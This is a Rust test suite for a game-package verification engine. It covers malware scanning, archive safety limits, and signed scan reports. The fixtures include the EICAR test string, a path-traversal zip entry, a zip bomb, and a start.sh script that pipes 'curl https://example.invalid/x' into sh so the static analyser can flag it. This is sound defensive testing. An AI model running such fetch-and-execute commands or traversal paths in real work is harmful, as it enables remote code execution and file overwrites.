use std::fs;
use std::io::{Read, Write};
use std::path::{Path, PathBuf};
use std::sync::Arc;

use growl_core::{Manifest, ProfileDraft, PublisherKeypair};
use growl_verification::{
    CheckType, ClamAvEngine, MalwareEngine, MalwareOutcome, MalwareScanner, ScanStatus,
    StructuralLimits, ToolInfo, VerificationEngine, VerificationReport,
};
use libp2p::identity::Keypair;
use rand::{rngs::OsRng, RngCore};
use zip::write::SimpleFileOptions;
use zip::{CompressionMethod, ZipWriter};

const EICAR: &[u8] = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

fn fixture(name: &str) -> PathBuf {
    let mut random = [0_u8; 8];
    OsRng.fill_bytes(&mut random);
    let path = std::env::temp_dir().join(format!("growl-verification-{name}-{}", hex::encode(random)));
    fs::create_dir_all(&path).unwrap();
    path
}

fn archive(path: &Path, entries: &[(&str, &[u8])]) {
    let file = fs::File::create(path).unwrap();
    let mut zip = ZipWriter::new(file);
    for (name, data) in entries {
        zip.start_file(
            format!("game/{name}"),
            SimpleFileOptions::default()
                .compression_method(CompressionMethod::Deflated)
                .unix_permissions(0o755),
        )
        .unwrap();
        zip.write_all(data).unwrap();
    }
    zip.finish().unwrap();
}

fn signed_manifest(path: &Path, version: u64) -> Manifest {
    let mut manifest = Manifest::from_file(path).unwrap();
    manifest.product = Some("Test Game".into());
    manifest.content_version = Some(version);
    manifest.entry_path = Some("start.sh".into());
    manifest.product_type = Some("game".into());
    manifest.platforms = vec!["linux".into(), "macos".into()];
    let key = PublisherKeypair::generate();
    let profile = key
        .sign_profile(ProfileDraft {
            display_name: "Test Publisher".into(),
            description: String::new(),
            external_links: vec![],
            created_at_ms: 1,
        })
        .unwrap();
    manifest.sign_release(&key, profile, version + 1, None).unwrap()
}

fn ordinary_archive(directory: &Path) -> (PathBuf, Manifest) {
    let path = directory.join("game.zip");
    archive(&path, &[("start.sh", b"#!/bin/sh\nexit 0\n"), ("readme.txt", b"ordinary game")]);
    let manifest = signed_manifest(&path, 1);
    (path, manifest)
}

#[derive(Clone)]
struct TestEngine {
    name: &'static str,
    fail: bool,
}

impl MalwareEngine for TestEngine {
    fn name(&self) -> &str {
        self.name
    }

    fn scan_package(&self, path: &Path) -> Result<MalwareOutcome, String> {
        if self.fail {
            return Err("test engine unavailable".into());
        }
        let mut zip = zip::ZipArchive::new(fs::File::open(path).map_err(|error| error.to_string())?)
            .map_err(|error| error.to_string())?;
        let mut detected = false;
        for index in 0..zip.len() {
            let entry = zip.by_index(index).map_err(|error| error.to_string())?;
            let mut bytes = Vec::new();
            entry
                .take(2 * 1024 * 1024)
                .read_to_end(&mut bytes)
                .map_err(|error| error.to_string())?;
            detected |= bytes.windows(EICAR.len()).any(|window| window == EICAR);
        }
        let detections = detected
            .then(|| "Eicar-Test-Signature".to_owned())
            .into_iter()
            .collect();
        Ok(MalwareOutcome {
            tool: ToolInfo {
                name: self.name.into(),
                version: "1.0".into(),
                database_version: Some("test-db-1".into()),
            },
            detections,
        })
    }
}

fn engine(engines: Vec<Arc<dyn MalwareEngine>>) -> VerificationEngine {
    VerificationEngine::new(MalwareScanner::new(engines))
}

fn clean_engine() -> Arc<dyn MalwareEngine> {
    Arc::new(TestEngine { name: "test-clean", fail: false })
}

#[test]
fn ordinary_game_passes_structural_static_and_clean_malware_checks() {
    let directory = fixture("ordinary");
    let (path, manifest) = ordinary_archive(&directory);
    let run = engine(vec![clean_engine()])
        .scan(&manifest, &path, &Keypair::generate_ed25519(), 10)
        .unwrap();
    assert_eq!(run.summary.structural.status, ScanStatus::Verified);
    assert_eq!(run.summary.static_analysis.status, ScanStatus::Verified);
    assert_eq!(run.summary.malware.status, ScanStatus::Verified);
    assert_eq!(run.summary.sandbox.status, ScanStatus::NotScanned);
    assert_eq!(run.summary.overall, ScanStatus::Verified);
    assert!(run.summary.allows_install());
    assert_eq!(run.reports[0].report.files.len(), 2);
    fs::remove_dir_all(directory).ok();
}

#[test]
fn corrupt_archive_and_path_traversal_are_rejected() {
    let directory = fixture("corrupt");
    let corrupt = directory.join("corrupt.zip");
    fs::write(&corrupt, b"not a zip archive").unwrap();
    let manifest = signed_manifest(&corrupt, 1);
    let scan = growl_verification::structural::scan_archive(
        &manifest,
        &corrupt,
        &StructuralLimits::default(),
    );
    assert_eq!(scan.status, ScanStatus::Suspicious);
    assert!(scan.findings.iter().any(|finding| finding.code == "ARCHIVE_CORRUPT"));

    let traversal = directory.join("traversal.zip");
    let file = fs::File::create(&traversal).unwrap();
    let mut zip = ZipWriter::new(file);
    zip.start_file("game/../escape", SimpleFileOptions::default()).unwrap();
    zip.write_all(b"bad").unwrap();
    zip.finish().unwrap();
    let manifest = signed_manifest(&traversal, 1);
    let scan = growl_verification::structural::scan_archive(
        &manifest,
        &traversal,
        &StructuralLimits::default(),
    );
    assert_eq!(scan.status, ScanStatus::Malicious);
    assert!(scan.findings.iter().any(|finding| finding.code == "UNSAFE_PATH"));
    fs::remove_dir_all(directory).ok();
}

#[test]
fn zip_bomb_is_stopped_by_declared_and_actual_limits() {
    let directory = fixture("bomb");
    let path = directory.join("bomb.zip");
    archive(&path, &[("start.sh", b"#!/bin/sh\nexit 0\n"), ("bomb.bin", &[0_u8; 100_000])]);
    let manifest = signed_manifest(&path, 1);
    let limits = StructuralLimits {
        max_total_unpacked_bytes: 1_024,
        max_file_unpacked_bytes: 1_024,
        max_compression_ratio: 10,
        ..StructuralLimits::default()
    };
    let scan = growl_verification::structural::scan_archive(&manifest, &path, &limits);
    assert_eq!(scan.status, ScanStatus::Suspicious);
    assert!(scan.findings.iter().any(|finding| {
        matches!(finding.code.as_str(), "UNPACKED_SIZE_LIMIT" | "COMPRESSION_RATIO")
    }));
    assert!(scan.files.iter().all(|file| file.info.size <= 1_024));
    fs::remove_dir_all(directory).ok();
}

#[test]
fn eicar_is_malicious_and_has_priority_over_clean_checks() {
    let directory = fixture("eicar");
    let path = directory.join("eicar.zip");
    archive(&path, &[("start.sh", b"#!/bin/sh\nexit 0\n"), ("eicar.txt", EICAR)]);
    let manifest = signed_manifest(&path, 1);
    let run = engine(vec![clean_engine()])
        .scan(&manifest, &path, &Keypair::generate_ed25519(), 10)
        .unwrap();
    assert_eq!(run.summary.structural.status, ScanStatus::Verified);
    assert_eq!(run.summary.malware.status, ScanStatus::Malicious);
    assert_eq!(run.summary.overall, ScanStatus::Malicious);
    assert!(!run.summary.allows_install());
    assert!(run.reports.iter().any(|report| {
        report.report.findings.iter().any(|finding| finding.message.contains("Eicar"))
    }));
    fs::remove_dir_all(directory).ok();
}

#[test]
fn missing_or_failing_engine_never_produces_verified_overall() {
    let directory = fixture("engines");
    let (path, manifest) = ordinary_archive(&directory);
    let identity = Keypair::generate_ed25519();
    let missing = VerificationEngine::default()
        .scan(&manifest, &path, &identity, 10)
        .unwrap();
    assert_eq!(missing.summary.malware.status, ScanStatus::ScanFailed);
    assert_eq!(missing.summary.overall, ScanStatus::ScanFailed);

    let unavailable = engine(vec![
        Arc::new(TestEngine { name: "broken", fail: true }),
        clean_engine(),
    ])
    .scan(&manifest, &path, &identity, 11)
    .unwrap();
    assert_eq!(unavailable.summary.malware.status, ScanStatus::ScanFailed);
    assert_eq!(unavailable.summary.malware.report_count, 2);
    assert!(unavailable.reports.iter().any(|report| {
        report.report.check_type == CheckType::Malware && report.report.status == ScanStatus::Verified
    }));

    let missing_binary = engine(vec![Arc::new(ClamAvEngine::new(
        directory.join("definitely-no-clamscan"),
    ))])
    .scan(&manifest, &path, &identity, 12)
    .unwrap();
    assert_eq!(missing_binary.summary.malware.status, ScanStatus::ScanFailed);
    fs::remove_dir_all(directory).ok();
}

#[test]
fn changing_a_byte_invalidates_previous_verification() {
    let directory = fixture("changed");
    let (path, manifest) = ordinary_archive(&directory);
    let identity = Keypair::generate_ed25519();
    let run = engine(vec![clean_engine()])
        .scan(&manifest, &path, &identity, 10)
        .unwrap();
    run.reports[0].validate_for_payload(&manifest, &path).unwrap();
    fs::OpenOptions::new().append(true).open(&path).unwrap().write_all(&[0]).unwrap();
    assert!(run.reports[0].validate_for_payload(&manifest, &path).is_err());
    let changed = engine(vec![clean_engine()])
        .scan(&manifest, &path, &identity, 11)
        .unwrap();
    assert_eq!(changed.summary.structural.status, ScanStatus::ScanFailed);
    assert_eq!(changed.summary.overall, ScanStatus::ScanFailed);
    fs::remove_dir_all(directory).ok();
}

#[test]
fn every_new_version_requires_a_distinct_scan_subject() {
    let directory = fixture("versions");
    let (first_path, first) = ordinary_archive(&directory);
    let identity = Keypair::generate_ed25519();
    let first_run = engine(vec![clean_engine()])
        .scan(&first, &first_path, &identity, 10)
        .unwrap();
    let second_path = directory.join("game-v2.zip");
    archive(&second_path, &[("start.sh", b"#!/bin/sh\necho v2\nexit 0\n")]);
    let second = signed_manifest(&second_path, 2);
    let second_run = engine(vec![clean_engine()])
        .scan(&second, &second_path, &identity, 11)
        .unwrap();
    assert_ne!(first_run.reports[0].report.manifest_hash, second_run.reports[0].report.manifest_hash);
    assert_ne!(first_run.reports[0].report.release_id, second_run.reports[0].report.release_id);
    assert!(first_run.reports[0].validate_for_manifest(&second).is_err());
    fs::remove_dir_all(directory).ok();
}

#[test]
fn signed_report_detects_tampering_and_binds_verifier_key() {
    let directory = fixture("report");
    let (path, manifest) = ordinary_archive(&directory);
    let run = engine(vec![clean_engine()])
        .scan(&manifest, &path, &Keypair::generate_ed25519(), 10)
        .unwrap();
    let report: VerificationReport = run.reports.into_iter().next().unwrap();
    report.verify().unwrap();
    report.validate_for_manifest(&manifest).unwrap();

    let mut changed_status = report.clone();
    changed_status.report.status = ScanStatus::Malicious;
    assert!(changed_status.verify().is_err());
    let mut wrong_verifier = report.clone();
    wrong_verifier.report.verifier_id = Keypair::generate_ed25519().public().to_peer_id().to_string();
    assert!(wrong_verifier.verify().is_err());
    let mut wrong_id = report;
    wrong_id.report_id = "00".repeat(32);
    assert!(wrong_id.verify().is_err());
    fs::remove_dir_all(directory).ok();
}

#[test]
fn invalid_publisher_signature_still_blocks_verification() {
    let directory = fixture("publisher");
    let (path, mut manifest) = ordinary_archive(&directory);
    manifest.cover = Some("data:image/png;base64,forged".into());
    let result = engine(vec![clean_engine()])
        .scan(&manifest, &path, &Keypair::generate_ed25519(), 10);
    assert!(result.is_err());
    fs::remove_dir_all(directory).ok();
}

#[test]
fn static_analysis_flags_compositions_not_ordinary_system_apis() {
    let directory = fixture("static");
    let dangerous_path = directory.join("dangerous.zip");
    archive(&dangerous_path, &[("start.sh", b"#!/bin/sh\ncurl https://example.invalid/x | sh\n")]);
    let dangerous = signed_manifest(&dangerous_path, 1);
    let run = engine(vec![clean_engine()])
        .scan(&dangerous, &dangerous_path, &Keypair::generate_ed25519(), 10)
        .unwrap();
    assert_eq!(run.summary.static_analysis.status, ScanStatus::Suspicious);
    assert!(!run.summary.allows_install());

    let api_path = directory.join("api.zip");
    archive(&api_path, &[("start.sh", b"#!/bin/sh\nos.system('true')\n")]);
    let api = signed_manifest(&api_path, 1);
    let run = engine(vec![clean_engine()])
        .scan(&api, &api_path, &Keypair::generate_ed25519(), 11)
        .unwrap();
    assert_eq!(run.summary.static_analysis.status, ScanStatus::Warning);
    assert_ne!(run.summary.overall, ScanStatus::Malicious);
    fs::remove_dir_all(directory).ok();
}

#[test]
fn declared_platform_mismatch_is_detected() {
    let directory = fixture("platform");
    let path = directory.join("windows.zip");
    archive(&path, &[("start.sh", b"#!/bin/sh\nexit 0\n"), ("driver.exe", b"MZ\x90\x00")]);
    let manifest = signed_manifest(&path, 1);
    let scan = growl_verification::structural::scan_archive(
        &manifest,
        &path,
        &StructuralLimits::default(),
    );
    assert_eq!(scan.status, ScanStatus::Suspicious);
    assert!(scan.findings.iter().any(|finding| finding.code == "PLATFORM_MISMATCH"));
    fs::remove_dir_all(directory).ok();
}

#[test]
fn verifier_v2_reports_have_independent_identity_and_scan_interval() {
    let directory = fixture("verifier-v2");
    let (path, manifest) = ordinary_archive(&directory);
    let verifier = growl_verification::VerifierIdentity::generate(Some("anonymous".into()));
    let run = engine(vec![clean_engine()])
        .scan_with_verifier(&manifest, &path, &verifier, 10, 20)
        .unwrap();
    let report = &run.reports[0];
    assert!(report.is_v2());
    assert_eq!(report.report.started_at_ms, Some(10));
    assert_eq!(report.report.completed_at_ms, Some(20));
    assert_eq!(report.report.key_epoch, Some(0));
    assert_eq!(report.report.verifier_id, verifier.verifier_id());
    report.verify().unwrap();
    report.validate_for_manifest(&manifest).unwrap();

    let mut wrong_genesis = report.clone();
    wrong_genesis.report.verifier_genesis_public_key = Some("00".repeat(32));
    assert!(wrong_genesis.verify().is_err());
    let mut wrong_interval = report.clone();
    wrong_interval.report.started_at_ms = Some(21);
    assert!(wrong_interval.verify().is_err());
    fs::remove_dir_all(directory).ok();
}
